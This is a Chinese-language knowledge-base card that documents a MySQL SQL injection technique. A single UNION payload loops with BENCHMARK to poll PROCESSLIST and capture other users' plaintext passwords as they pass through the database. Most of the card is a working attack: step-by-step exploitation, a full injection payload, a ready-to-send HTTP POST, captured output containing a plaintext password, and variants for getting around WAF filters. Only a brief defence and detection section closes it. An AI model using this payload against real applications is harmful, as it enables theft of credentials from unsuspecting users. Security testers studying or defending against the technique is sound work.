---
id: web-generic-sqli-mysql-benchmark-single-statement-processlist-poll-loop
title: 单条注入 SQL 内 BENCHMARK 循环 + 用户变量 @snoop 累积：一次请求轮询 PROCESSLIST 覆盖他人 SQL 的瞬态窗口
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-benchmark-user-variable-single-statement-poll-loop
tags:
- sqli
- mysql
- benchmark
- user-variable
- processlist
- information-schema
- single-request
- union-injection
- time-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
verification:
  verified_by: verifier-V1547
  verified_at: '2026-12-25T18:49:29+08:00'
  notes: 已对照原文与图28 实测输出核对：BENCHMARK(5000000)+@snoop 单语句循环 payload 与原文 POLL_PAYLOAD 逐项一致，2.03s/3.62s/5000 字符与明文捕获与截图一致；与同篇 HTTP 轮询卡为同 sink 不同触发机制（单请求库内循环 vs 多线程 HTTP 轮询），dedup_review 边界成立；未在本机复跑。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-benchmark-single-statement-processlist-poll-loop/
draft: false
kb_aliases:
- BENCHMARK 循环轮询
- 单条 SQL 内循环
- '@snoop 累积捕获'
- 用户变量循环轮询
- 单请求 PROCESSLIST 轮询
- BENCHMARK 赋值循环
- MySQL 单语句循环
---

## 一句话结论

把「多线程 HTTP 轮询 PROCESSLIST」整个搬进一条注入 SQL：`WHERE BENCHMARK(N, @snoop := …)` 在数据库内部循环 N 次，每轮用聚合 `MAX(INFO)` 扫 `information_schema.PROCESSLIST` 抓他人正在执行、含明文凭据的语句，用 `CONCAT_WS` 累积进会话变量 `@snoop`，循环结束后经 `UNION SELECT CAST(@snoop AS CHAR(5000))` 一次回显。攻击者只发 1 个 POST，不依赖 PHP 并发，轮询频率是数据库内部的微秒级，也没有 HTTP 轮询的 CSRF 刷新盲区。

## 原理

- **为什么需要单语句循环**：多请求 HTTP 轮询依赖应用多 worker 并发才能转起来，周期受 HTTP RTT 限制（原文实测平均约 2ms）；若命中登录成功分支还会重置 CSRF token 造成刷新盲区（94% 捕获里仍有漏网）。把循环放进一条 SQL 后，每轮只是数据库执行引擎里一次 `BENCHMARK` 表达式求值，间隔远小于 HTTP 往返，一次请求即可对整个瞬态窗口反复覆盖，结果一次带回（原文对比：1 次 POST vs 1621 次 POST）。
- **`BENCHMARK(count, expr)` 的用法**：反复求值 `expr` 共 count 次并返回 0。把赋值表达式 `@snoop := …` 直接当第二个参数，每轮都会重新求值——若只是把子查询写进 `SELECT`，优化器可能只计算一次，起不到循环累积作用。
- **求值顺序**：`WHERE` 先于 `SELECT` 求值，而 `@snoop` 是会话级用户变量，所以循环结束时 `@snoop` 里正是最终结果；外层 `UNION SELECT …` 把它当普通列回显即可。
- **关键子句各自的作用**：
  - `CAST(@snoop AS CHAR(5000))`：UNION 第 2 列继承原查询 `username` 的 `VARCHAR(32)` 类型，不 CAST 会被截断；原文取 5000，实测回显 5000 字符。
  - `COLLATE utf8_general_ci`：`INFO` 是 utf8mb4，与注入点原查询其他列排序规则不一致会报 `Illegal mix of collations`，需统一。
  - `FROM (SELECT 1) AS t`：恒一行派生表，让 `WHERE` 能挂 `BENCHMARK`，并保证 `UNION` 返回恰好一行。
  - `(SELECT MAX(INFO) FROM information_schema.PROCESSLIST WHERE …)`：用聚合 `MAX(INFO)` 强制真实扫描所有行；改用 `LIMIT 1` 会被优化器提前短路，循环虽快却没真正扫过 PROCESSLIST。
  - `ID != CONNECTION_ID()`：排除轮询者自身连接。
  - `INFO LIKE 'INSERT INTO level4_users%'`：不带前导 `%`——轮询 SQL 自身以 `SELECT` 开头，不会自匹配；只盯目标表的插入语句。
  - `INFO LIKE '%MD5(%'`：只取含 `MD5(...)` 的语句，即带明文密码的那条。
  - `LEFT(CONCAT_WS(0x0a, NULLIF(@snoop, ''), NULLIF(COALESCE(<抓取值>, ''), '')), 5000)`：`CONCAT_WS` 用换行累积多轮结果；`NULLIF(…,'')` 把空串变 NULL 让 `CONCAT_WS` 跳过空分隔；`COALESCE` 处理 NULL；`LEFT(…,5000)` 限长防变量过大。
  - `-- `：注释掉原查询剩余部分，保证语法合法。
- **与上游手法的关系**：本卡是 PROCESSLIST.INFO 跨会话截获明文的“单语句轮询”变体，安全前提相同（`INFO` 瞬态窗口、明文进入 SQL 函数参数如 `MD5('$password')`、注入账号可见目标会话的 `PROCESS` 权限）。
- **时序**：原文把受害者语句用 `IF(SLEEP(2), …)` 拉长窗口；攻击者比受害者晚 0.5s 发一次注入 POST，`BENCHMARK(5000000, …)` 约 3 秒的循环覆盖整个窗口。实测受害者注册 2.03s 返回、攻击者 POST 3.62s 返回并带回含明文 `SuperSecret123!` 的捕获内容。

## 触发条件

- MySQL（原文实验 5.7.26），注入点可 UNION 回显且列数可对齐。
- 应用在 SQL 语句里对明文做哈希（`MD5('$password')` 等），明文短时出现在 `PROCESSLIST.INFO`。
- 注入账号具备跨会话可见性（`PROCESS` 权限；或按过滤逻辑与目标会话同用户）。
- `BENCHMARK` 未被 WAF/黑名单/驱动拦截；PHP `max_execution_time`、反向代理/网关超时允许约数秒的执行时间。
- 目标 SQL 的执行窗口与循环时间重叠（太短时用 `SLEEP` 类子句拉长或靠并发补充）。

## 利用步骤

1. 先确认 PROCESSLIST 跨会话读取可用（列数对齐、回显位置、`COLLATE utf8_general_ci` 规避排序规则冲突）。
2. 选 UNION 第 2 列作为回显列，准备 `CAST(@snoop AS CHAR(N)) COLLATE utf8_general_ci`。
3. 估算窗口与 `BENCHMARK` 次数：先空跑一次看耗时（原文 5,000,000 次约 3s），使循环时长覆盖目标语句的执行时长。
4. 确定时机：受害者触发后稍等（原文 0.5s，因受害者语句里有 `SLEEP(2)`），再发一次注入 POST。
5. 读取响应第 2 列即 `@snoop`，其中按换行累积了多轮命中的 `INFO` 原文；正则 `MD5\('([^']+)'\)` 即可取出明文。
6. 需要更多命中可重复发送；回显太短时增大 CAST 长度或 `LEFT` 上限；结束后清理测试数据。

## PoC

注入 payload（填在登录框 username 等可注入字段，3 列对齐原 `SELECT id, username, password_hash`）：

```sql
' UNION SELECT 1, CAST(@snoop AS CHAR(5000)) COLLATE utf8_general_ci, 'x'
FROM (SELECT 1) AS t
WHERE BENCHMARK(5000000, @snoop := LEFT(CONCAT_WS(0x0a,
  NULLIF(@snoop, ''),
  NULLIF(COALESCE((
    SELECT MAX(INFO) FROM information_schema.PROCESSLIST
    WHERE ID != CONNECTION_ID()
      AND INFO LIKE 'INSERT INTO level4_users%'
      AND INFO LIKE '%MD5(%'
  ), ''), '')
), 5000)) = 0 -- 
```

完整一次请求：

```http
POST /index.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

csrf=<token>&action=login&username=' UNION SELECT 1, CAST(@snoop AS CHAR(5000)) COLLATE utf8_general_ci, 'x' FROM (SELECT 1) AS t WHERE BENCHMARK(5000000, @snoop := LEFT(CONCAT_WS(0x0a, NULLIF(@snoop, ''), NULLIF(COALESCE((SELECT MAX(INFO) FROM information_schema.PROCESSLIST WHERE ID != CONNECTION_ID() AND INFO LIKE 'INSERT INTO level4_users%' AND INFO LIKE '%MD5(%'), ''), '')), 5000)) = 0 -- &password=x
```

响应第 2 列节选（原文实测 5000 字符，多条重复命中）：

```text
INSERT INTO level4_users (username, password_hash) VALUES ('snoop_http_1798062723_000', MD5('SuperSecret123!')) ON DUPLICATE KEY UPDATE password_hash = IF(SLEEP(2), password_hash, password_hash) -- '
```

时间线（原文实测）：[B] 受害者注册返回 2.03s；[A] 注入 POST 返回 3.62s；捕获长度 5000，含明文 `SuperSecret123!`。未在本机复跑。

## 变体与关联

- [[web-generic-sqli-mysql-processlist-info-cross-session-plaintext-capture]]：同目标的多请求 HTTP 轮询版本（8 线程、约 2ms 一轮、90%–94% 捕获）；本卡是单请求、库内循环的自包含变体。
- 关联（同 sink，不同用途）：[[web-generic-sqli-mysql-clause-position-injection-matrix]]、[[web-generic-sqli-mssql-dmv-current-query-read]]。
- 变体：`BENCHMARK` 被过滤时可换其他能反复求值的手段（如 `SLEEP` 驱动循环、堆叠多条语句轮询）；`MAX(INFO)` 可换其他聚合强制全扫（如 `GROUP_CONCAT(INFO)`）；也可用 `GROUP_CONCAT` 直接累积多行而非用户变量。
- 边界：需页面回显 UNION 第 2 列；语句执行达数秒，可能撞 PHP `max_execution_time`/网关超时；`BENCHMARK` 常被 WAF 黑名单；`INFO` 有长度截断（原文所引源码注释称默认 100，实际以版本为准），单轮取到的语句可能不完整，需多轮拼接并注意用户变量跨请求残留。

## 检测与防御

- **根治**：参数化查询；在应用层完成哈希后再以参数绑定写入，明文不进入 SQL 文本。
- **最小权限**：Web 业务数据库账号不授予 `PROCESS`；按应用/租户拆独立低权限账号。
- **WAF/数据库审计**：对 `BENCHMARK(`、`information_schema.PROCESSLIST`、`@变量 :=` 长循环、`CAST(@… AS CHAR(` 做拦截或告警；审计慢查询/长耗时查询里反复读取 PROCESSLIST 的语句。
- **限时**：配置 `max_execution_time`、Web/PHP 与网关超时，缩短单语句长循环的可用时长（辅助）。
- **响应监测**：接口响应中出现 `INSERT INTO … MD5(` 等 SQL 原文、或响应异常变长，视为可疑。
